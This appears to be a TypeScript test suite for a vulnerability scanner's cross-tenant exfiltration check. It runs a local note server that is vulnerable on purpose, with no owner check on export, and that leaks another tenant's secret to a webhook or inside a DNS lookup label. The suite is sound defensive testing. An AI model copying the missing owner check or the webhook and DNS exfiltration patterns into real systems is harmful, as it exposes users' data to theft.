/**
 * Rung-1 loopback (< 5s): `kovo-run --prove egress_exfil` end to end over a REAL canary broker. b's `role:'victimSetup'` stores
 * a host-minted victim canary (registered as a watched `principal_b_canary` run secret); a's same-operation export
 * `role:'control'` (a's own note) and `role:'probe'` (b's note) each carry their own live `oobCanary`. The 127.0.0.1
 * target's webhook reaches the broker with the lab egress sink's host-HMAC'd preamble, the broker attests the echoed
 * canary by digest only (`CanaryHit.watchedSecretEchoes`), the drain threads it through `ProveOobCallback`, and the
 * untouched kernel `assessEgressExfil` settles both rounds:
 *   - a vulnerable cross-tenant export confirms (digest-only receipt, no plaintext anywhere in the callbacks);
 *   - a's own-secret export rejects `egress_exfil_self_secret`; a script with no silent twin rejects fail closed;
 *   - an owner-checking clean twin and a callback without the HMAC'd preamble both reject (0 FP);
 *   - on a lab target, a this-run preamble from a non-target container (lab proxy) rejects (0 FP) while the same
 *     callback from a live target container confirms (shared `peerAttestationAdmits` scope);
 *   - a DNS-only leak from a target container, resolved through the lab sinkhole, confirms the same way; the same lookup
 *     without the secret rejects (0 FP);
 *   - the route is a preflight-accepted, AuthZ, unleased settlement.
 */
import { liveHostRuntime } from '../src/server/core/fx/host-runtime.ts'
import { SECRET_READBACK_REPLY } from '../src/server/boundary/transport/canary-broker-readback-reply.ts'
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { after, before, describe, it } from 'node:test'
import { CanaryBroker } from '../src/server/boundary/transport/canary-broker.ts'
import {
  labEgressPreambleHeaderLine,
  registerWatchedRunSecret,
} from '../src/server/boundary/transport/canary-broker-egress-capture.ts'
import type {
  HostWireAuthCustody,
  WireBindingHmac,
} from '../src/server/core/ports/kernel-host-ports.ts'
import type { RuntimeHttpRequest } from '../src/server/core/ports/kovo-scan-runtime.ts'
import type { HostFactLog } from '../src/server/host-fact-log.ts'
import '../src/server/storage/oob-relay.ts'
import { createCodingProveHost } from '../src/server/verify/coding-prove/index.ts'
import type { CodingProveHostOptions } from '../src/server/verify/coding-prove/prove-host.ts'
import {
  bindRecordedEvidence,
  createProveHostFactLog,
  createProveHostKernel,
  NO_ROLE_DENIAL_WITNESSES,
} from '../src/server/verify/coding-prove/prove-host-ports.ts'
import { bindBrokerOobCustody } from '../src/server/verify/coding-prove/oob/carrier-mint.ts'
import { PROVE_OOB_DRAIN_WINDOW } from '../src/server/verify/coding-prove/oob/custody-session.ts'
import {
  resolveOracleRoute,
  routeSettlesNonAuthz,
} from '../src/server/verify/coding-prove/prove-oracle-routing.ts'
import { quietWindowHoldOf } from '../src/server/verify/coding-prove/prove-quiet-window.ts'
import {
  NO_SESSION_JARS,
  attestedPersonas,
  boundKernelSnapshotTestPort,
  proveHostTestPorts,
} from './helpers/prove-host-test-ports.ts'
import {
  OOB_DIRECT_TARGET,
  type OobTargetScope,
} from '../src/server/verify/coding-prove/oob/custody-snapshot.ts'
import { startTestLabSinkhole, type TestLabSinkhole } from './helpers/lab-dns-sinkhole.ts'
import { NO_REDEEMED_TOKEN_BROKER } from '../src/server/verify/coding-prove/prove-redeemed-token-custody.ts'
import { TEST_SOURCE_REPO } from './helpers/source-repo.ts'
import { valueOf } from './helpers/result-arms.ts'

type TargetMode = 'vulnerable' | 'owner_checked' | 'no_preamble' | 'dns_leak' | 'dns_lookup'

const PERSONAS = [
  { id: 'alice', tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
  { id: 'bob', tenant: 't-b', role: 'member', authenticated: true, routingHeaders: {} },
] as const
const TENANT: Readonly<Record<string, string>> = { alice: 't-a', bob: 't-b' }
const sha256 = (v: string): string => createHash('sha256').update(v).digest('hex')
const pause = (ms: number) => new Promise(resolve => setTimeout(resolve, ms))

const exportArms = (controlNote: string, probeNote: string): string => `
const exportNote = async n => kovo.user('alice').fetch('/api/export', {
  method: 'POST',
  json: { noteId: (await n.json()).id, webhook: kovo.mint('oobCanary') },
})
await kovo.control(() => exportNote(${controlNote}))
await kovo.probe(() => exportNote(${probeNote}))`

const SEED = `const s = await kovo.control('victimSetup', () => kovo.user('bob').fetch('/api/notes', {
  method: 'POST',
  json: { body: kovo.mint('victimCanary') },
}))`
const OWN = `const own = await kovo.user('alice').fetch('/api/notes', { method: 'POST', json: { body: 'own note' } })`
const CROSS_TENANT_SCRIPT = `${SEED}\n${OWN}${exportArms('own', 's')}`
const SELF_SECRET_SCRIPT =
  `${SEED}\n${OWN}\n` +
  `const mine = await kovo.user('alice').fetch('/api/notes', { method: 'POST', json: { body: kovo.mint('victimCanary') } })` +
  exportArms('own', 'mine')
const NO_TWIN_SCRIPT = `${SEED}
const { id } = await s.json()
await kovo.probe(() => kovo.user('alice').fetch('/api/export', { method: 'POST', json: { noteId: id, webhook: kovo.mint('oobCanary') } }))`

let broker: CanaryBroker
let target: Server
let targetOrigin = ''
let mode: TargetMode = 'vulnerable'
let runId = ''
/** The lab container the egress sink attributes the target's outbound callback to. */
let callbackContainer = 'c1'
/** The run's lab DNS sinkhole, the resolver of the `dns_*` targets. */
let sinkhole: TestLabSinkhole | null = null
const notes = new Map<string, { owner: string; body: string }>()

/**
 * One strictly increasing host clock for send spans, broker receipts and the watch close: a sub-millisecond loopback
 * on a raw wall clock can tie a strict kernel `before` (control end = probe send) and flake as a control-window reject.
 */
let lastHostMs = 0
const hostNow = (): number => (lastHostMs = Math.max(Date.now(), lastHostMs + 1))

before(async () => {
  broker = new CanaryBroker({ now: hostNow })
  await broker.startListener({ host: '127.0.0.1', port: 0 })
  target = createServer((req, res) => {
    let raw = ''
    req.on('data', c => (raw += c))
    req.on('end', () => {
      void (async () => {
        const persona = String(req.headers['authorization'] ?? '').replace(/^Bearer token-/, '')
        const body = JSON.parse(raw || '{}') as Record<string, string>
        res.setHeader('content-type', 'application/json')
        if (req.url === '/api/notes') {
          const id = `n${notes.size + 1}`
          notes.set(id, { owner: persona, body: String(body['body'] ?? '') })
          return void res.end(JSON.stringify({ id }))
        }
        // The host asks whether the sender may read the note itself: only its owner may, in every mode.
        const read = req.method === 'GET' && notes.get(String(req.url).replace('/api/notes/', ''))
        if (read && read.owner === persona) return void res.end(JSON.stringify({ body: read.body }))
        const note = notes.get(String(body['noteId']))
        if (!note || (mode === 'owner_checked' && note.owner !== persona)) {
          res.statusCode = 403
          return void res.end('{"error":"forbidden"}')
        }
        if (mode === 'dns_leak' || mode === 'dns_lookup') {
          const token = new URL(String(body['webhook'])).pathname.split('/').at(-1)
          await pause(5)
          await sinkhole!.resolve(`${mode === 'dns_leak' ? note.body : 'static'}.${token}.example`)
          await pause(5)
          return void res.end('{"ok":true}')
        }
        // The lab egress sink stamps the host-HMAC'd preamble on the target's outbound callback.
        const [name = '', value = ''] = labEgressPreambleHeaderLine({
          runId,
          containerId: callbackContainer,
          connId: 'k1',
        })
          .trim()
          .split(': ')
        await pause(5)
        const hit = await fetch(String(body['webhook']), {
          method: 'POST',
          headers: {
            'content-type': 'application/json',
            ...(mode === 'no_preamble' ? {} : { [name]: value }),
          },
          body: JSON.stringify({ exported: note.body }),
          signal: AbortSignal.timeout(2_000),
        })
        await hit.text()
        await pause(5)
        res.end('{"ok":true}')
      })().catch((err: unknown) => {
        res.statusCode = 500
        res.end(String(err))
      })
    })
  })
  await new Promise<void>(resolve => target.listen(0, '127.0.0.1', resolve))
  targetOrigin = `http://127.0.0.1:${(target.address() as AddressInfo).port}`
})

after(async () => {
  target.closeAllConnections()
  await new Promise<void>(resolve => target.close(() => resolve()))
  await broker.stopListener()
  broker.closeOob()
})

/** The broker's persona-vault custody of a hop sent as `persona` (its bearer atom, persona-bound like the real broker). */
const vaultCustodyOf = (persona: string): HostWireAuthCustody => {
  const atom = createHash('sha256').update(`atom:${persona}`).digest('hex') as WireBindingHmac
  return {
    wireCredentialAtoms: [{ carrier: 'header', name: 'authorization', valueHmac: atom }],
    setCookieTransitions: [],
    livenessAblatedAtomHmac: null,
    hostPersonaBinding: { kind: 'persona', personaHandle: persona, atomHmacs: [atom] },
  }
}

/** Loopback send recording every hop (persona bearer credential, host start / duration) into `factLog`. */
function loopbackSend(factLog: HostFactLog): CodingProveHostOptions['send'] {
  let seq = 0
  return async (persona: string, req: RuntimeHttpRequest, signal: AbortSignal) => {
    const url = new URL(req.url)
    const headers = { ...(req.headers ?? {}), authorization: `Bearer token-${persona}` }
    const startedAt = hostNow()
    const res = await fetch(url, {
      method: req.method,
      headers,
      ...(req.body !== undefined ? { body: req.body } : {}),
      signal,
    })
    const body = await res.text()
    const respHeaders = Object.fromEntries(res.headers.entries())
    const exchangeId = `${runId}:x${++seq}`
    const brokerReq = {
      origin: url.origin,
      method: req.method.toUpperCase(),
      pathAndQuery: `${url.pathname}${url.search}`,
      headers,
      ...(req.body !== undefined ? { body: req.body } : {}),
    }
    factLog.recordBrokerExchange(
      exchangeId,
      brokerReq as never,
      {
        ...brokerReq,
        status: res.status,
        reqHeaders: headers,
        respHeaders,
        body,
        bodyPreview: body,
        bodyTruncated: false,
        durationMs: hostNow() - startedAt,
      } as never,
      {
        actorTenant: TENANT[persona] ?? null,
        startedAt,
        wireAuthCustody: vaultCustodyOf(persona),
      },
    )
    return {
      status: res.status,
      headers: { ...respHeaders, 'x-kovo-exchange-id': exchangeId },
      body,
    }
  }
}

async function proveEgress(
  id: string,
  targetMode: TargetMode,
  script: string,
  scope: OobTargetScope = OOB_DIRECT_TARGET,
  container = 'c1',
) {
  mode = targetMode
  runId = id
  callbackContainer = container
  notes.clear()
  const counters: string[] = []
  const judged: (readonly string[])[] = []
  const factLog = createProveHostFactLog()
  const recording = bindRecordedEvidence(factLog, loopbackSend(factLog))
  const ports = proveHostTestPorts()
  const host = createCodingProveHost({
    runHorizon: { kind: 'unbounded', reason: 'test_round_timeout_only' },
    accountStanding: { kind: 'incomplete', why: 'no_set_up_record' },
    ...{ runId, targetOrigin, personas: attestedPersonas([...PERSONAS]) },
    runtime: liveHostRuntime,
    ...{ send: recording.send, evidence: recording.evidence, kernel: createProveHostKernel() },
    ...{ endSession: NO_SESSION_JARS, getRoleDenialWitnesses: NO_ROLE_DENIAL_WITNESSES },
    forkRoleWitnesses: { kind: 'unavailable', reason: 'test_no_role_denial_ledger' },
    sessionEndingRounds: { kind: 'unavailable', reason: 'test_no_run_broker' },
    redeemedTokens: NO_REDEEMED_TOKEN_BROKER,
    oobCustody: bindBrokerOobCustody(broker, runId, targetOrigin, scope, hostNow),
    sourceRepo: TEST_SOURCE_REPO,
    declaredRoutes: { kind: 'unavailable', reason: 'test_no_declared_routes' },
    kernelSnapshots: boundKernelSnapshotTestPort({
      onDirectKernelEvaluated: ids => void judged.push(ids),
    }),
    browserPort: { kind: 'unavailable', reason: 'test_no_rendered_browser' },
    sendWebsocket: { kind: 'unavailable', reason: 'test_no_websocket_transport' },
    ...{
      originQuiesce: ports.originQuiesce,
      fsSentinels: ports.fsSentinels,
      credentialVault: ports.credentialVault,
      targetLogs: ports.targetLogs,
      dbSnapshots: ports.dbSnapshots,
      planeCaptures: ports.planeCaptures,
      statementJournal: { kind: 'unavailable', reason: 'test_no_lab_db' },
      forkUniverse: ports.forkUniverse,
    },
    onCounter: (name: string) => counters.push(name),
  })
  // A silent probe token otherwise waits out the full 15s drain window.
  using _narrowed = PROVE_OOB_DRAIN_WINDOW.narrowForTests(400)
  const outcome = await host.runProofScript({ oracle: 'egress_exfil', script })
  return { outcome, counters, judged }
}

describe('egress_exfil routing: broker watchedSecretEchoes -> assessEgressExfil', () => {
  it('the drain threads the broker hit echo digest + preamble attestation into ProveOobCallback', async () => {
    const id = 'egress-drain-shape'
    const port = bindBrokerOobCustody(broker, id, targetOrigin, OOB_DIRECT_TARGET)
    assert.equal(port.kind, 'bound')
    const secret = `kovo_vc_${'7'.repeat(24)}`
    const dispose = registerWatchedRunSecret(id, {
      secretKind: 'principal_b_canary',
      value: secret,
    })
    try {
      const live = valueOf(port.mintOobCallback('live', SECRET_READBACK_REPLY))
      const [name = '', value = ''] = labEgressPreambleHeaderLine({
        runId: id,
        containerId: 'c1',
        connId: 'k1',
      })
        .trim()
        .split(': ')
      await fetch(live.value, {
        method: 'POST',
        headers: { [name]: value },
        body: `leak=${secret}`,
      })
      const [cb, ...rest] = await port.drainOobEvents([live.token], {
        deadlineMs: Date.now() + 2_000,
        signal: AbortSignal.timeout(2_000),
      })
      assert.equal(rest.length, 0)
      assert.deepEqual(cb?.watchedSecretEchoes, [
        { secretKind: 'principal_b_canary', secretSha256: sha256(secret), plane: 'body' },
      ])
      assert.deepEqual(cb?.peerAttestation, {
        kind: 'attested',
        runId: id,
        containerId: 'c1',
        connId: 'k1',
      })
      assert.ok(!JSON.stringify(cb).includes(secret), 'digest only, never the raw secret')
    } finally {
      dispose()
    }
  })

  it("confirms a's export of b's seeded secret with a silent twin, in both rounds", async () => {
    const { outcome, counters } = await proveEgress(
      'egress-vuln',
      'vulnerable',
      CROSS_TENANT_SCRIPT,
    )
    assert.equal(outcome.confirmed, true, JSON.stringify(outcome))
    const receipt = outcome.receipt as Record<string, Record<string, unknown>>
    for (const round of [receipt['round1'], receipt['round2']]) {
      assert.equal(round?.['oracle'], 'egress_exfil')
      assert.equal(round?.['vulnClass'], 'cross_tenant_exfiltration')
      assert.match(String(round?.['victimSecretSha256']), /^[0-9a-f]{64}$/)
      assert.equal((round?.['exchangeIds'] as unknown[]).length, 3)
    }
    assert.equal(counters.filter(c => c === 'coding_prove.egress_exfil.confirmed').length, 2)
  })

  it("rejects a's own-secret export as egress_exfil_self_secret", async () => {
    const { outcome } = await proveEgress('egress-self', 'vulnerable', SELF_SECRET_SCRIPT)
    assert.equal(outcome.confirmed, false)
    assert.equal(outcome.reasonCode, 'egress_exfil_self_secret', JSON.stringify(outcome))
  })

  it('rejects a probe with no silent twin fail closed before draining', async () => {
    const { outcome, judged } = await proveEgress('egress-no-twin', 'vulnerable', NO_TWIN_SCRIPT)
    assert.deepEqual(judged, [], 'refused before the kernel: nothing to account for')
    assert.equal(outcome.confirmed, false)
    assert.equal(outcome.reasonCode, 'missing_egress_exfil_arms', JSON.stringify(outcome))
  })

  it('a re-bound seed is refused before draining, never judged on its first exchange', async () => {
    // `a`'s own canary write in `kovo.setup` is the probe's marked setup: the seed slot holds two exchanges.
    const again = `await kovo.setup(() => kovo.user('alice').fetch('/api/notes', {
  method: 'POST',
  json: { body: kovo.mint('victimCanary') },
}))`
    const script = `${SEED}\n${again}\n${OWN}${exportArms('own', 's')}`
    const { outcome, judged } = await proveEgress('egress-rebound', 'vulnerable', script)
    assert.deepEqual(judged, [], 'refused before the kernel: nothing to account for')
    assert.equal(outcome.confirmed, false)
    assert.equal(outcome.reasonCode, 'ambiguous_role_slot', JSON.stringify(outcome))
    assert.match(outcome.hint ?? '', /victimSetup holds 2 exchanges/)
  })

  it('an owner-checking clean twin never confirms (0 FP)', async () => {
    const { outcome, counters, judged } = await proveEgress(
      'egress-clean',
      'owner_checked',
      CROSS_TENANT_SCRIPT,
    )
    assert.equal(judged.length, 1, 'the kernel reject is accounted for once')
    assert.match(String(judged[0]), /^egress-clean:x\d+$/, 'by its probe exchange')
    assert.ok(counters.includes('kis.direct.egress_exfil_evaluated'))
    assert.equal(outcome.confirmed, false)
    assert.equal(outcome.reasonCode, 'egress_exfil_no_victim_echo', JSON.stringify(outcome))
  })

  it('a callback without the host-HMAC egress preamble is never an attested echo (0 FP)', async () => {
    const { outcome } = await proveEgress('egress-unattested', 'no_preamble', CROSS_TENANT_SCRIPT)
    assert.equal(outcome.confirmed, false)
    assert.equal(outcome.reasonCode, 'egress_exfil_no_victim_echo', JSON.stringify(outcome))
  })

  it('a lab target admits only its live target containers: a this-run lab-proxy callback never confirms (0 FP)', async () => {
    const lab: OobTargetScope = {
      kind: 'lab',
      origins: new Set([targetOrigin]),
      targetContainers: () => new Set(['c-app', 'c-worker']),
      relay: 'bound',
    }
    const proxy = await proveEgress(
      'egress-lab-proxy',
      'vulnerable',
      CROSS_TENANT_SCRIPT,
      lab,
      'c-proxy',
    )
    assert.equal(proxy.outcome.confirmed, false)
    assert.equal(
      proxy.outcome.reasonCode,
      'egress_exfil_no_victim_echo',
      JSON.stringify(proxy.outcome),
    )
    assert.ok(!proxy.counters.includes('coding_prove.egress_exfil.confirmed'))
    const app = await proveEgress('egress-lab-app', 'vulnerable', CROSS_TENANT_SCRIPT, lab, 'c-app')
    assert.equal(app.outcome.confirmed, true, JSON.stringify(app.outcome))
  })

  it('a DNS-only leak confirms through the lab sinkhole; the same lookup without the secret rejects (0 FP)', async () => {
    const lab: OobTargetScope = {
      kind: 'lab',
      origins: new Set([targetOrigin]),
      targetContainers: () => new Set(['c-app']),
      relay: 'bound',
    }
    const prove = async (id: string, targetMode: TargetMode) => {
      sinkhole = await startTestLabSinkhole({ runId: id, labelRunId: id, containerId: 'c-app' })
      try {
        return (await proveEgress(id, targetMode, CROSS_TENANT_SCRIPT, lab, 'c-app')).outcome
      } finally {
        await sinkhole.close()
        sinkhole = null
      }
    }
    const leak = await prove('egress-dns-leak', 'dns_leak')
    assert.equal(leak.confirmed, true, JSON.stringify(leak))
    const twin = await prove('egress-dns-twin', 'dns_lookup')
    assert.equal(twin.confirmed, false)
    assert.equal(twin.reasonCode, 'egress_exfil_no_victim_echo', JSON.stringify(twin))
  })

  it('routes egress_exfil (any case / padding) to the AuthZ, unleased egress_exfil settlement', () => {
    for (const name of ['egress_exfil', ' EGRESS_EXFIL ']) {
      const route = resolveOracleRoute(name)
      assert.equal(route?.canonical, 'egress_exfil', name)
      assert.equal(route.settlement, 'egress_exfil', name)
      assert.equal(routeSettlesNonAuthz(route), false, name)
      assert.equal(quietWindowHoldOf(name), null, name)
    }
  })
})
